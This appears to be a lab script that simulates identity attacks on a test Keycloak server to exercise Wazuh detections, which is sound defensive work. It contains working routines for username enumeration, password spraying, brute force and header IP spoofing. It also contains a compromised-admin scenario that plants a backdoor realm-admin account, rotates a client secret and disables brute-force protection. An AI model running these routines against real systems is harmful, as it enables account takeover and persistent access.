"""Identity attack simulations against the lab Keycloak.

Source IPs are spoofed with X-Forwarded-For (Keycloak trusts it in this lab) and
come from the RFC 5737 documentation ranges, so they can never be real hosts.

    python scripts/simulate.py all
    python scripts/simulate.py brute-force
"""
import argparse
import time

import requests

from lab import KEYCLOAK, REALM, kc_admin, kc_realm_admin_token, kc_user

TOKEN_URL = f"{KEYCLOAK}/realms/{REALM}/protocol/openid-connect/token"
CLIENT = "legacy-portal"  # public client with the password grant enabled


def password_login(username, password, ip):
    r = requests.post(TOKEN_URL, headers={"X-Forwarded-For": ip}, timeout=10, data={
        "grant_type": "password", "client_id": CLIENT, "scope": "openid",
        "username": username, "password": password,
    })
    return r.status_code == 200


def enumeration(ip="192.0.2.77"):
    """Probe for valid usernames: every miss is a user_not_found event."""
    names = ["admin", "administrator", "root", "test", "jsmith", "sysadmin", "backup", "helpdesk"]
    print(f"[enumeration] {ip} probing {len(names)} usernames")
    for name in names:
        password_login(name, "Password1!", ip)
        time.sleep(0.3)


def password_spray(ip="198.51.100.23"):
    """One common password against many real accounts."""
    users = ["alice", "bob", "carol", "erin", "frank", "grace", "heidi"]
    print(f"[spray] {ip} trying 'Winter2026!' against {len(users)} accounts")
    for user in users:
        password_login(user, "Winter2026!", ip)
        time.sleep(0.3)


def brute_force(ip="203.0.113.66", user="dave"):
    """Wordlist attack on one account. The last guess is dave's real (weak) password."""
    wordlist = ["123456", "password", "qwerty123", "letmein", "dave2026", "Welcome1",
                "Password123!", "Spring2026!", "iloveyou", "Dave123!", "Autumn2026!", "Summer2026!"]
    print(f"[brute-force] {ip} guessing {len(wordlist)} passwords for {user}")
    for guess in wordlist:
        if password_login(user, guess, ip):
            print(f"[brute-force] SUCCESS: {user}:{guess}")
            break
        time.sleep(0.3)
    # Give Wazuh time to correlate and fire the active response, then try to reuse the account.
    time.sleep(20)
    ok = password_login(user, "Summer2026!", ip)
    print(f"[brute-force] attacker retry after response: {'still works' if ok else 'blocked (account disabled)'}")


def admin_abuse(ip="203.0.113.200"):
    """A phished realm admin account sets up persistence and weakens defenses."""
    print(f"[admin-abuse] {ip} logged in as it-admin")
    token = kc_realm_admin_token(ip)

    if not kc_user("svc-backup", token):
        kc_admin("POST", "/users", token, ip, json={
            "username": "svc-backup", "enabled": True, "firstName": "Backup", "lastName": "Service",
            "email": "svc-backup@itdr.lab", "emailVerified": True,
            "credentials": [{"type": "password", "value": "B4ckd00r!2026", "temporary": False}],
        })
    backdoor = kc_user("svc-backup", token)

    rm = kc_admin("GET", "/clients", token, ip, params={"clientId": "realm-management"})[0]
    realm_admin = kc_admin("GET", f"/clients/{rm['id']}/roles/realm-admin", token, ip)
    kc_admin("POST", f"/users/{backdoor['id']}/role-mappings/clients/{rm['id']}", token, ip, json=[realm_admin])
    print("[admin-abuse] created svc-backup and granted realm-admin")

    payroll = kc_admin("GET", "/clients", token, ip, params={"clientId": "payroll-api"})[0]
    kc_admin("POST", f"/clients/{payroll['id']}/client-secret", token, ip)
    print("[admin-abuse] regenerated payroll-api client secret")

    realm = kc_admin("GET", "", token, ip)
    realm["bruteForceProtected"] = False
    kc_admin("PUT", "", token, ip, json=realm)
    print("[admin-abuse] disabled brute force protection")


def normal_traffic():
    """A few legitimate logins so the dashboards show a baseline."""
    for user, pw, ip in [("alice", "Alice-Lab-2026!", "10.20.0.11"), ("bob", "Bob-Lab-2026!", "10.20.0.12"),
                         ("carol", "Carol-Lab-2026!", "10.20.0.13"), ("erin", "Erin-Lab-2026!", "10.20.0.14")]:
        password_login(user, pw, ip)
    print("[baseline] 4 legitimate logins")


SCENARIOS = {
    "baseline": normal_traffic,
    "enumeration": enumeration,
    "spray": password_spray,
    "brute-force": brute_force,
    "admin-abuse": admin_abuse,
}

if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("scenario", choices=["all", *SCENARIOS])
    args = p.parse_args()
    for name, fn in SCENARIOS.items():
        if args.scenario in ("all", name):
            fn()
            time.sleep(2)
